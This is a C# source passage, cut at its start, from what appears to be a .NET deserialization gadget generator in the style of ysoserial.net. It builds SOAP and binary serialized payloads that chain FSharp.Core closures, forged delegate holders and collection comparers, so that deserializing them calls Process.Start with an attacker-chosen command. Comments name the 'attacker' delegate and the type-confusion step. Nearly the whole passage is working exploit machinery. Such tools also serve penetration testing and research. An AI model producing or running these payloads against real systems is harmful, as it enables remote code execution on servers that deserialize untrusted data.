                    && ((!string.IsNullOrEmpty(source.Prefix)
                            && attribute.LocalName == source.Prefix)
                        || (string.IsNullOrEmpty(source.Prefix)
                            && attribute.LocalName == "xmlns"));
                if (!ownDeclaration)
                    replacement.Attributes.Append(
                        (XmlAttribute)attribute.CloneNode(true));
            }
            while (source.FirstChild != null)
                replacement.AppendChild(source.FirstChild);
            source.ParentNode.ReplaceChild(replacement, source);

            RemoveSoapNamespaceDeclarations(document, sourceNamespace);
            if (document.GetElementsByTagName(alias, sourceNamespace).Count != 0)
                throw new SerializationException("SOAP alias " + alias
                    + " remained after its structural rewrite.");
            return replacement;
        }

        private static void RemoveSoapNamespaceDeclarations(XmlDocument document,
            string namespaceValue)
        {
            const string xmlnsNamespace = "http://www.w3.org/2000/xmlns/";
            foreach (XmlNode node in document.GetElementsByTagName("*"))
            {
                XmlElement element = node as XmlElement;
                if (element == null) continue;
                for (int i = element.Attributes.Count - 1; i >= 0; i--)
                {
                    XmlAttribute attribute = element.Attributes[i];
                    if (attribute.NamespaceURI == xmlnsNamespace
                        && string.Equals(attribute.Value, namespaceValue,
                            StringComparison.Ordinal))
                        element.Attributes.RemoveAt(i);
                }
            }
        }

        private static List<string> CaptureSoapLeafValues(XmlDocument document)
        {
            var values = new List<string>();
            foreach (XmlNode node in document.GetElementsByTagName("*"))
            {
                XmlElement element = node as XmlElement;
                if (element == null) continue;
                bool hasElementChild = false;
                foreach (XmlNode child in element.ChildNodes)
                {
                    if (child is XmlElement)
                    {
                        hasElementChild = true;
                        break;
                    }
                }
                if (!hasElementChild)
                    values.Add(element.InnerText);
            }
            return values;
        }

        private static void AssertSoapLeafValues(XmlDocument document,
            IList<string> expected)
        {
            List<string> actual = CaptureSoapLeafValues(document);
            if (actual.Count != expected.Count)
                throw new SerializationException("SOAP QName rewriting changed the leaf "
                    + "value count.");
            for (int i = 0; i < actual.Count; i++)
            {
                if (!string.Equals(actual[i], expected[i], StringComparison.Ordinal))
                    throw new SerializationException("SOAP QName rewriting changed leaf "
                        + "text at position " + i + ".");
            }
        }

        private static void AssertNoSoapProxyMetadata(XmlDocument document)
        {
            string authoringAssembly = typeof(TypeConfuseDelegateFSharpGenerator)
                .Assembly.FullName;
            string emptyAuthoringNamespace =
                SoapServices.CodeXmlNamespaceForClrTypeNamespace("", authoringAssembly);
            string generatorAuthoringNamespace =
                SoapServices.CodeXmlNamespaceForClrTypeNamespace(
                    typeof(TypeConfuseDelegateFSharpGenerator).Namespace,
                    authoringAssembly);
            const string xmlnsNamespace = "http://www.w3.org/2000/xmlns/";

            foreach (XmlNode node in document.GetElementsByTagName("*"))
            {
                XmlElement element = node as XmlElement;
                if (element == null) continue;
                if (IsSoapProxyNamespace(element.NamespaceURI,
                        emptyAuthoringNamespace, generatorAuthoringNamespace))
                    throw new SerializationException("The finished SOAP document still "
                        + "contains a generation-only element namespace.");

                foreach (XmlAttribute attribute in element.Attributes)
                {
                    if (attribute.NamespaceURI == xmlnsNamespace
                        && IsSoapProxyNamespace(attribute.Value,
                            emptyAuthoringNamespace, generatorAuthoringNamespace))
                    {
                        throw new SerializationException("The finished SOAP document still "
                            + "declares a generation-only namespace.");
                    }
                }
            }
        }

        private static bool IsSoapProxyNamespace(string value,
            string emptyAuthoringNamespace, string generatorAuthoringNamespace)
        {
            return !string.IsNullOrEmpty(value)
                && (value.IndexOf(SoapAliasBase, StringComparison.Ordinal) >= 0
                    || string.Equals(value, emptyAuthoringNamespace,
                        StringComparison.Ordinal)
                    || string.Equals(value, generatorAuthoringNamespace,
                        StringComparison.Ordinal));
        }

        private static XmlElement FindSoapElement(XmlDocument document,
            string fullTypeName, string assemblyName)
        {
            string targetNamespace = SoapServices.CodeXmlNamespaceForClrTypeNamespace(
                "", assemblyName);
            string localName = XmlConvert.EncodeLocalName(fullTypeName);
            string canonicalTargetNamespace = CanonicalSoapNamespace(targetNamespace);
            XmlElement match = null;
            int count = 0;
            foreach (XmlNode node in document.GetElementsByTagName("*"))
            {
                XmlElement element = node as XmlElement;
                if (element == null
                    || !string.Equals(element.LocalName, localName,
                        StringComparison.Ordinal)
                    || !string.Equals(CanonicalSoapNamespace(element.NamespaceURI),
                        canonicalTargetNamespace, StringComparison.Ordinal))
                    continue;
                match = element;
                count++;
            }
            if (count != 1)
                throw new SerializationException("Expected exactly one SOAP element for "
                    + fullTypeName + ", found " + count + ".");
            return match;
        }

        private static string CanonicalSoapNamespace(string value)
        {
            // XmlMinifier URL-decodes namespace URIs and removes the optional space after
            // each assembly-identity comma. Compare only those equivalent lexical forms;
            // do not loosen the type name or any other part of the namespace.
            return Uri.UnescapeDataString(value).Replace(", ", ",");
        }

        private static void AssertSoapOperatorText(XmlDocument document,
            XmlElement root, string executable, string arguments)
        {
            XmlElement elementsMember = null;
            foreach (XmlNode child in root.ChildNodes)
            {
                XmlElement element = child as XmlElement;
                if (element != null && string.Equals(element.LocalName, "Elements",
                    StringComparison.Ordinal))
                {
                    elementsMember = element;
                    break;
                }
            }
            if (elementsMember == null)
                throw new SerializationException("The SOAP HashSet root has no Elements "
                    + "member.");

            XmlElement array = ResolveSoapReference(document, elementsMember);
            var items = new List<XmlElement>();
            foreach (XmlNode child in array.ChildNodes)
            {
                XmlElement element = child as XmlElement;
                if (element != null && string.Equals(element.LocalName, "item",
                    StringComparison.Ordinal))
                    items.Add(element);
            }
            if (items.Count != 2)
                throw new SerializationException("The SOAP HashSet Elements array must "
                    + "contain exactly two strings; found " + items.Count + ".");

            string first = ResolveSoapReference(document, items[0]).InnerText;
            string second = ResolveSoapReference(document, items[1]).InnerText;
            if (!string.Equals(first, executable, StringComparison.Ordinal)
                || !string.Equals(second, arguments, StringComparison.Ordinal))
            {
                throw new SerializationException("SOAP processing changed the executable "
                    + "or argument text.");
            }
        }

        private static XmlElement ResolveSoapReference(XmlDocument document,
            XmlElement element)
        {
            string href = element.GetAttribute("href");
            if (string.IsNullOrEmpty(href)) return element;
            if (href.Length < 2 || href[0] != '#')
                throw new SerializationException("SOAP member has an unsupported href: "
                    + href + ".");

            string id = href.Substring(1);
            XmlElement match = null;
            foreach (XmlNode node in document.GetElementsByTagName("*"))
            {
                XmlElement candidate = node as XmlElement;
                if (candidate == null || !string.Equals(candidate.GetAttribute("id"), id,
                    StringComparison.Ordinal))
                    continue;
                if (match != null)
                    throw new SerializationException("SOAP document contains duplicate id "
                        + id + ".");
                match = candidate;
            }
            if (match == null)
                throw new SerializationException("SOAP href references missing id "
                    + id + ".");
            return match;
        }

        [Serializable]
        private sealed class SoapHashSetProxy : ISerializable
        {
            private readonly SoapFromFunctionsProxy comparer;
            private readonly string[] elements;

            internal SoapHashSetProxy(SoapFromFunctionsProxy comparer,
                string executable, string arguments)
            {
                this.comparer = comparer;
                // HashSet processes every serialized array item. Keeping both entries even
                // when their text is equal still reaches Equals before the duplicate is dropped.
                elements = new string[] { executable, arguments };
            }

            private SoapHashSetProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP HashSet proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "Root");
                info.AddValue("Version", 2);
                info.AddValue("Comparer", comparer, typeof(object));
                info.AddValue("Capacity", 3);
                info.AddValue("Elements", elements, typeof(string[]));
            }
        }

        [Serializable]
        private sealed class SoapFromFunctionsProxy : ISerializable
        {
            private readonly SoapHashFunctionProxy hash;
            private readonly SoapAdaptProxy eq;

            internal SoapFromFunctionsProxy(SoapHashFunctionProxy hash,
                SoapAdaptProxy eq)
            {
                this.hash = hash;
                this.eq = eq;
            }

            private SoapFromFunctionsProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP comparer proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "Comparer");
                info.AddValue("hash", hash, typeof(object));
                info.AddValue("eq", eq, typeof(object));
            }
        }

        [Serializable]
        private sealed class SoapAdaptProxy : ISerializable
        {
            private readonly SoapLookupFunctionProxy f;

            internal SoapAdaptProxy(SoapLookupFunctionProxy f)
            {
                this.f = f;
            }

            private SoapAdaptProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP Adapt proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "Adapt");
                info.AddValue("f", f, typeof(object));
            }
        }

        [Serializable]
        private sealed class SoapHashFunctionProxy : ISerializable
        {
            private readonly SoapListProxy target;

            internal SoapHashFunctionProxy(SoapListProxy target)
            {
                this.target = target;
            }

            private SoapHashFunctionProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP hash proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "Hash");
                var entry = new SoapDelegateEntryProxy(
                    ConverterType(Int20Type()), Mscorlib20, target,
                    Mscorlib20, ListStringType(), "IndexOf", null);
                info.AddValue("f", new SoapDelegateProxy(entry,
                    new SoapMethodInfoProxy("IndexOf", Mscorlib20,
                        ListStringType(), "Int32 IndexOf(System.String)")),
                    typeof(object));
            }
        }

        [Serializable]
        private sealed class SoapLookupFunctionProxy : ISerializable
        {
            private readonly SoapSortedLookupProxy target;

            internal SoapLookupFunctionProxy(SoapSortedLookupProxy target)
            {
                this.target = target;
            }

            private SoapLookupFunctionProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP lookup proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                string resultType = FSharpStringBoolType() + ", "
                    + TargetFSharpIdentity;
                SetSoapAlias(info, "Lookup");

                var benign = new SoapDelegateEntryProxy(
                    ConverterType(resultType), Mscorlib20, null,
                    TargetFSharpIdentity, OperatorIntrinsics,
                    "UnaryDynamicImpl", null);
                // The physical head is the attacker. DelegateSerializationHolder reverses
                // the walk, restoring logical order UnaryDynamicImpl -> SortedList.get_Item.
                // Both slots have one reference argument and one reference return, but their
                // declared return types differ: this is the required TypeConfuseDelegate step.
                var attacker = new SoapDelegateEntryProxy(
                    ObjectConverterType(), Mscorlib20, target,
                    Mscorlib20, "System.Collections.SortedList", "get_Item", benign);

                info.AddValue("f", new SoapDelegateProxy(attacker,
                    new SoapMethodInfoProxy("get_Item", Mscorlib20,
                        "System.Collections.SortedList",
                        "System.Object get_Item(System.Object)"),
                    new SoapMethodInfoProxy("UnaryDynamicImpl",
                        TargetFSharpIdentity, OperatorIntrinsics,
                        FSharpStringBoolType()
                            + " UnaryDynamicImpl[String,Boolean](System.String)",
                        new Type[] { typeof(string), typeof(bool) })),
                    typeof(object));
            }
        }

        [Serializable]
        private sealed class SoapInvokeProxy : ISerializable
        {
            private readonly SoapBinaryDynamicProxy f;
            private readonly string t;

            internal SoapInvokeProxy(SoapBinaryDynamicProxy f, string executable)
            {
                this.f = f;
                t = executable;
            }

            private SoapInvokeProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP Invoke proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "Inner");
                info.AddValue("f", f, typeof(object));
                info.AddValue("t", t, typeof(string));
            }
        }

        [Serializable]
        private sealed class SoapBinaryDynamicProxy : ISerializable
        {
            internal SoapBinaryDynamicProxy()
            {
            }

            private SoapBinaryDynamicProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP BinaryDynamic proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "Binary");
                info.AddValue("minfo", new SoapMethodInfoProxy("Start", System20,
                    "System.Diagnostics.Process",
                    "System.Diagnostics.Process Start(System.String, System.String)"),
                    typeof(MethodInfo));
            }
        }

        [Serializable]
        private sealed class SoapSortedLookupProxy : ISerializable
        {
            private readonly object[] keys;
            private readonly object[] values;

            internal SoapSortedLookupProxy(string executable, object inner)
            {
                // HashSet calls Equals(existing, new). Its first serialized element is the
                // executable, so Adapt looks up exactly this one key and invokes the returned
                // function with the arguments string. One key also makes ordering independent
                // of target culture while a null comparer remains valid for BinarySearch.
                keys = new object[] { executable };
                values = new object[] { inner };
            }

            private SoapSortedLookupProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP SortedList proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(SortedList));
                info.AddValue("keys", keys, typeof(object[]));
                info.AddValue("values", values, typeof(object[]));
                info.AddValue("_size", keys.Length);
                info.AddValue("version", keys.Length);
                info.AddValue("comparer", null, typeof(IComparer));
                info.AddValue("keyList", null);
                info.AddValue("valueList", null);
            }
        }

        [Serializable]
        private sealed class SoapListProxy : ISerializable
        {
            internal SoapListProxy()
            {
            }

            private SoapListProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP List proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, "List");
                info.AddValue("_items", new string[0], typeof(string[]));
                info.AddValue("_size", 0);
                info.AddValue("_version", 0);
            }
        }

        [Serializable]
        private sealed class SoapDelegateEntryProxy : ISerializable
        {
            private readonly string delegateType;
            private readonly string delegateAssembly;
            private readonly object target;
            private readonly string targetAssembly;
            private readonly string targetType;
            private readonly string method;
            private readonly SoapDelegateEntryProxy next;

            internal SoapDelegateEntryProxy(string delegateType,
                string delegateAssembly, object target, string targetAssembly,
                string targetType, string method, SoapDelegateEntryProxy next)
            {
                this.delegateType = delegateType;
                this.delegateAssembly = delegateAssembly;
                this.target = target;
                this.targetAssembly = targetAssembly;
                this.targetType = targetType;
                this.method = method;
                this.next = next;
            }

            private SoapDelegateEntryProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP delegate entry is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(object).Assembly.GetType(DelegateEntry, true));
                info.AddValue("type", delegateType);
                info.AddValue("assembly", delegateAssembly);
                info.AddValue("target", target);
                info.AddValue("targetTypeAssembly", targetAssembly);
                info.AddValue("targetTypeName", targetType);
                info.AddValue("methodName", method);
                info.AddValue("delegateEntry", next);
            }
        }

        [Serializable]
        private sealed class SoapDelegateProxy : ISerializable
        {
            private readonly SoapDelegateEntryProxy entry;
            private readonly SoapMethodInfoProxy[] methods;

            internal SoapDelegateProxy(SoapDelegateEntryProxy entry,
                params SoapMethodInfoProxy[] methods)
            {
                this.entry = entry;
                this.methods = methods;
            }

            private SoapDelegateProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP delegate holder is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(object).Assembly.GetType(DelegateHolder, true));
                info.AddValue("Delegate", entry);
                for (int i = 0; i < methods.Length; i++)
                    info.AddValue("method" + i, methods[i], typeof(MethodInfo));
            }
        }

        [Serializable]
        private sealed class SoapMethodInfoProxy : ISerializable
        {
            private readonly string name;
            private readonly string assemblyName;
            private readonly string className;
            private readonly string signature;
            private readonly Type[] genericArguments;

            internal SoapMethodInfoProxy(string name, string assemblyName,
                string className, string signature)
                : this(name, assemblyName, className, signature, null)
            {
            }

            internal SoapMethodInfoProxy(string name, string assemblyName,
                string className, string signature, Type[] genericArguments)
            {
                this.name = name;
                this.assemblyName = assemblyName;
                this.className = className;
                this.signature = signature;
                this.genericArguments = genericArguments;
            }

            private SoapMethodInfoProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP method record is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(object).Assembly.GetType(MemberInfoHolder, true));
                info.AddValue("Name", name, typeof(string));
                info.AddValue("AssemblyName", assemblyName, typeof(string));
                info.AddValue("ClassName", className, typeof(string));
                info.AddValue("Signature", signature, typeof(string));
                info.AddValue("MemberType", (int)MemberTypes.Method);
                info.AddValue("GenericArguments", genericArguments, typeof(Type[]));
            }
        }

        // These three FSharpFunc subclasses are generation-only, assignable stand-ins for the
        // three FromConverter objects. Their visible serialization records contain exactly one
        // f field and a CLR2 DelegateSerializationHolder graph. This avoids serializing CLR4's
        // RuntimeMethodInfo representation, which CLR2 cannot reconstruct.
        [Serializable]
        private sealed class HashFunction : FSharpFunc<string, int>, ISerializable
        {
            private readonly List<string> target = new List<string>();

            internal HashFunction()
            {
            }

            private HashFunction(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only hash function is never deserialized.");
            }

            public override int Invoke(string value)
            {
                return target.IndexOf(value);
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetFromConverterWireType(info, Int20Type());
                info.AddValue("f", new LegacyDelegateProxy(new LegacyDelegateEntryProxy(
                    ConverterType(Int20Type()), Mscorlib20, target, Mscorlib20,
                    ListStringType(), "IndexOf", null),
                    new LegacyMethodInfoProxy("IndexOf", Mscorlib20,
                        ListStringType(), "Int32 IndexOf(System.String)")),
                    typeof(Converter<string, int>));
            }
        }

        [Serializable]
        private sealed class StringBoolFunction : FSharpFunc<string, bool>, ISerializable
        {
            private readonly string executable;

            internal StringBoolFunction(string executable)
            {
                this.executable = executable;
            }

            private StringBoolFunction(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only inner function is never deserialized.");
            }

            public override bool Invoke(string value)
            {
                return string.IsNullOrEmpty(value);
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                LegacyDelegateEntryProxy benign = new LegacyDelegateEntryProxy(
                    ConverterType(Bool20Type()), Mscorlib20, null, Mscorlib20,
                    "System.String", "IsNullOrEmpty", null);

                // DelegateSerializationHolder reverses this linked walk when restoring the
                // invocation list. The attacker is the physical head so the logical order is
                // benign first, then closed Process.Start(executable, runtimeArgument).
                LegacyDelegateEntryProxy attacker = new LegacyDelegateEntryProxy(
                    ConverterType(Process20Type()), Mscorlib20, "target0", Mscorlib20,
                    "System.String", "Start", benign);

                SetFromConverterWireType(info, Bool20Type());
                info.AddValue("f", new LegacyDelegateProxy(attacker,
                    "target0", executable,
                    new LegacyMethodInfoProxy("Start", System20,
                        "System.Diagnostics.Process",
                        "System.Diagnostics.Process Start(System.String, System.String)"),
                    new LegacyMethodInfoProxy("IsNullOrEmpty", Mscorlib20,
                        "System.String", "Boolean IsNullOrEmpty(System.String)")),
                    typeof(Converter<string, bool>));
            }
        }

        [Serializable]
        private sealed class LookupFunction :
            FSharpFunc<string, FSharpFunc<string, bool>>, ISerializable
        {
            private readonly SortedLookup target;

            internal LookupFunction(SortedLookup target)
            {
                this.target = target;
            }

            private LookupFunction(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only lookup function is never deserialized.");
            }

            public override FSharpFunc<string, bool> Invoke(string value)
            {
                return target.Get(value);
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                string resultType = FSharpStringBoolType() + ", " + TargetFSharpIdentity;
                SetFromConverterWireType(info, resultType);
                info.AddValue("f", new LegacyDelegateProxy(new LegacyDelegateEntryProxy(
                    ConverterType(resultType), Mscorlib20, target, System20,
                    SortedLookupType(), "get_Item", null),
                    new LegacyMethodInfoProxy("get_Item", System20,
                        SortedLookupType(), FSharpStringBoolType()
                            + " get_Item(System.String)")),
                    typeof(Converter<string, FSharpFunc<string, bool>>));
            }
        }

        [Serializable]
        private sealed class SortedLookup : ISerializable
        {
            private readonly string[] keys;
            private readonly StringBoolFunction[] values;

            internal SortedLookup(string executable, string arguments,
                StringBoolFunction inner)
            {
                var ordered = new SortedList<string, StringBoolFunction>(
                    StringComparer.Ordinal);
                ordered.Add(executable, inner);
                if (!string.Equals(executable, arguments, StringComparison.Ordinal))
                    ordered.Add(arguments, inner);
                keys = new string[ordered.Count];
                values = new StringBoolFunction[ordered.Count];
                ordered.Keys.CopyTo(keys, 0);
                ordered.Values.CopyTo(values, 0);
            }

            private SortedLookup(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only sorted lookup is never deserialized.");
            }

            internal FSharpFunc<string, bool> Get(string value)
            {
                int index = Array.BinarySearch(keys, value, StringComparer.Ordinal);
                if (index < 0) throw new KeyNotFoundException(value);
                return values[index];
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(SortedList<string, FSharpFunc<string, bool>>));
                info.FullTypeName = SortedLookupType();
                info.AssemblyName = System20;
                info.AddValue("keys", keys, typeof(string[]));
                // The object declaration lets the array carry its own mapped FSharp base
                // element type. CLR2 receives FSharpFunc<string,bool>[], which is exactly
                // assignable to SortedList's values field.
                info.AddValue("values", values, typeof(object));
                info.AddValue("_size", keys.Length);
                info.AddValue("version", keys.Length);
                info.AddValue("comparer", StringComparer.Ordinal,
                    typeof(IComparer<string>));
                info.AddValue("keyList", null);
                info.AddValue("valueList", null);
            }
        }

        [Serializable]
        private sealed class LegacyDelegateEntryProxy : ISerializable
        {
            private readonly string delegateType;
            private readonly string delegateAssembly;
            private readonly object target;
            private readonly string targetAssembly;
            private readonly string targetType;
            private readonly string method;
            private readonly LegacyDelegateEntryProxy next;

            internal LegacyDelegateEntryProxy(string delegateType, string delegateAssembly,
                object target, string targetAssembly, string targetType, string method,
                LegacyDelegateEntryProxy next)
            {
                this.delegateType = delegateType;
                this.delegateAssembly = delegateAssembly;
                this.target = target;
                this.targetAssembly = targetAssembly;
                this.targetType = targetType;
                this.method = method;
                this.next = next;
            }

            private LegacyDelegateEntryProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only delegate entry is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(object).Assembly.GetType(DelegateEntry, true));
                info.AddValue("type", delegateType);
                info.AddValue("assembly", delegateAssembly);
                info.AddValue("target", target);
                info.AddValue("targetTypeAssembly", targetAssembly);
                info.AddValue("targetTypeName", targetType);
                info.AddValue("methodName", method);
                info.AddValue("delegateEntry", next);
            }
        }

        [Serializable]
        private sealed class LegacyDelegateProxy : ISerializable
        {
            private readonly LegacyDelegateEntryProxy entry;
            private readonly string namedTarget;
            private readonly object targetValue;
            private readonly LegacyMethodInfoProxy[] methods;

            internal LegacyDelegateProxy(LegacyDelegateEntryProxy entry,
                params LegacyMethodInfoProxy[] methods)
                : this(entry, null, null, methods)
            {
            }

            internal LegacyDelegateProxy(LegacyDelegateEntryProxy entry,
                string namedTarget, object targetValue,
                params LegacyMethodInfoProxy[] methods)
            {
                this.entry = entry;
                this.namedTarget = namedTarget;
                this.targetValue = targetValue;
                this.methods = methods;
            }

            private LegacyDelegateProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only delegate holder is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(object).Assembly.GetType(DelegateHolder, true));
                info.AddValue("Delegate", entry);
                if (namedTarget != null)
                    info.AddValue(namedTarget, targetValue);
                for (int i = 0; i < methods.Length; i++)
                    info.AddValue("method" + i, methods[i],
                        typeof(MethodInfo));
            }
        }

        // CLR4 serializes RuntimeMethodInfo directly, but CLR2 cannot construct that
        // runtime implementation from CLR4's record. Emit CLR2's stable
        // MemberInfoSerializationHolder contract explicitly so the delegate holder gets
        // every MethodInfo it needs, including the closed-static Process.Start binding.
        [Serializable]
        private sealed class LegacyMethodInfoProxy : ISerializable
        {
            private readonly string name;
            private readonly string assemblyName;
            private readonly string className;
            private readonly string signature;

            internal LegacyMethodInfoProxy(string name, string assemblyName,
                string className, string signature)
            {
                this.name = name;
                this.assemblyName = assemblyName;
                this.className = className;
                this.signature = signature;
            }

            private LegacyMethodInfoProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only method record is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info,
                StreamingContext context)
            {
                info.SetType(typeof(object).Assembly.GetType(MemberInfoHolder, true));
                info.AddValue("Name", name, typeof(string));
                info.AddValue("AssemblyName", assemblyName, typeof(string));
                info.AddValue("ClassName", className, typeof(string));
                info.AddValue("Signature", signature, typeof(string));
                info.AddValue("MemberType", (int)MemberTypes.Method);
                info.AddValue("GenericArguments", null, typeof(Type[]));
            }
        }

        [Serializable]
        private sealed class DictionaryMarshal : ISerializable
        {
            private readonly IEqualityComparer<string> comparer;
            private readonly KeyValuePair<string, string>[] pairs;

            internal DictionaryMarshal(IEqualityComparer<string> comparer,
                string executable, string arguments)
            {
                this.comparer = comparer;
                // CLR2 Dictionary inserts these in array order and calls equality as
                // (existing key, new key), preserving Process.Start(executable, arguments).
                pairs = new KeyValuePair<string, string>[]
                {
                    new KeyValuePair<string, string>(executable, "executable"),
                    new KeyValuePair<string, string>(arguments, "arguments"),
                };
            }

            private DictionaryMarshal(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only Dictionary marshal is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(Dictionary<string, string>));
                info.AddValue("Version", 2);
                info.AddValue("Comparer", comparer, typeof(IEqualityComparer<string>));
                info.AddValue("HashSize", 3);
                info.AddValue("KeyValuePairs", pairs,
                    typeof(KeyValuePair<string, string>[]));
            }
        }

        private sealed class FSharp20WritingBinder : SerializationBinder
        {
            private bool sawFromFunctions;
            private bool sawFromConverter;
            private bool sawAdapt;

            public override Type BindToType(string assemblyName, string typeName)
            {
                throw new NotSupportedException(
                    "The FSharp metadata binder is write-only.");
            }

            public override void BindToName(Type serializedType,
                out string assemblyName, out string typeName)
            {
                if (serializedType == null)
                    throw new SerializationException("The writing binder received a null type.");
                Type metadataType = MetadataType(serializedType);
                ValidateMetadataType(metadataType);

                assemblyName = metadataType.Assembly.FullName;
                typeName = metadataType.FullName;
                if (string.Equals(assemblyName, ToolFSharpIdentity,
                    StringComparison.Ordinal))
                    assemblyName = TargetFSharpIdentity;

                // This replacement is confined to formatter-owned type metadata. It maps
                // both direct FSharp records and FSharp generic arguments embedded in an
                // mscorlib generic type name; command strings never pass this method.
                typeName = typeName.Replace(ToolFSharpIdentity, TargetFSharpIdentity)
                    .Replace("Microsoft.FSharp.Collections.HashIdentity+FromFunctions@33",
                        TargetFromFunctionsStem)
                    .Replace("<StartupCode$FSharp-Core>.$Prim-types+FromConverter@3146",
                        TargetFromConverterStem)
                    .Replace("Microsoft.FSharp.Core.OptimizedClosures+Adapt@3034",
                        TargetAdaptStem);
            }

            internal void AssertComplete()
            {
                if (!sawFromFunctions || !sawFromConverter || !sawAdapt)
                    throw new SerializationException("The writing binder did not observe every "
                        + "required FSharp generated type.");
            }

            private void ValidateMetadataType(Type type)
            {
                if (type.HasElementType)
                {
                    ValidateMetadataType(type.GetElementType());
                    return;
                }
                if (type.IsGenericParameter) return;

                Type definition = type.IsGenericType ? type.GetGenericTypeDefinition() : type;
                Assembly assembly = definition.Assembly;
                if (string.Equals(assembly.GetName().Name, "FSharp.Core",
                    StringComparison.Ordinal))
                {
                    if (!string.Equals(assembly.FullName, ToolFSharpIdentity,
                        StringComparison.Ordinal))
                        throw new SerializationException("Unexpected FSharp.Core identity: "
                            + assembly.FullName + ".");

                    string name = definition.FullName;
                    bool allowed = string.Equals(name, FSharpFunc2, StringComparison.Ordinal)
                        || string.Equals(name, OptimizedFSharpFunc3, StringComparison.Ordinal)
                        || string.Equals(name, ToolFromFunctions, StringComparison.Ordinal)
                        || string.Equals(name, ToolFromConverter, StringComparison.Ordinal)
                        || string.Equals(name, ToolAdapt, StringComparison.Ordinal);
                    if (!allowed)
                        throw new SerializationException("Unexpected FSharp serialization type: "
                            + name + ".");
                    if (string.Equals(name, ToolFromFunctions, StringComparison.Ordinal))
                        sawFromFunctions = true;
                    if (string.Equals(name, ToolFromConverter, StringComparison.Ordinal))
                        sawFromConverter = true;
                    if (string.Equals(name, ToolAdapt, StringComparison.Ordinal))
                        sawAdapt = true;
                }

                if (type.IsGenericType)
                {
                    Type[] arguments = type.GetGenericArguments();
                    for (int i = 0; i < arguments.Length; i++)
                        ValidateMetadataType(arguments[i]);
                }
            }

            private static Type MetadataType(Type serializedType)
            {
                if (serializedType == typeof(DictionaryMarshal))
                    return typeof(Dictionary<string, string>);
                if (serializedType == typeof(HashFunction))
                    return CurrentFromConverterType(typeof(string), typeof(int));
                if (serializedType == typeof(StringBoolFunction))
                    return CurrentFromConverterType(typeof(string), typeof(bool));
                if (serializedType == typeof(LookupFunction))
                    return CurrentFromConverterType(typeof(string),
                        typeof(FSharpFunc<string, bool>));
                if (serializedType == typeof(SortedLookup))
                    return typeof(SortedList<string, FSharpFunc<string, bool>>);
                if (serializedType == typeof(StringBoolFunction[]))
                    return typeof(FSharpFunc<string, bool>[]);
                if (serializedType == typeof(LegacyDelegateProxy))
                    return typeof(object).Assembly.GetType(DelegateHolder, true);
                if (serializedType == typeof(LegacyDelegateEntryProxy))
                    return typeof(object).Assembly.GetType(DelegateEntry, true);
                if (serializedType == typeof(LegacyMethodInfoProxy))
                    return typeof(object).Assembly.GetType(MemberInfoHolder, true);
                return serializedType;
            }
        }
    }
}
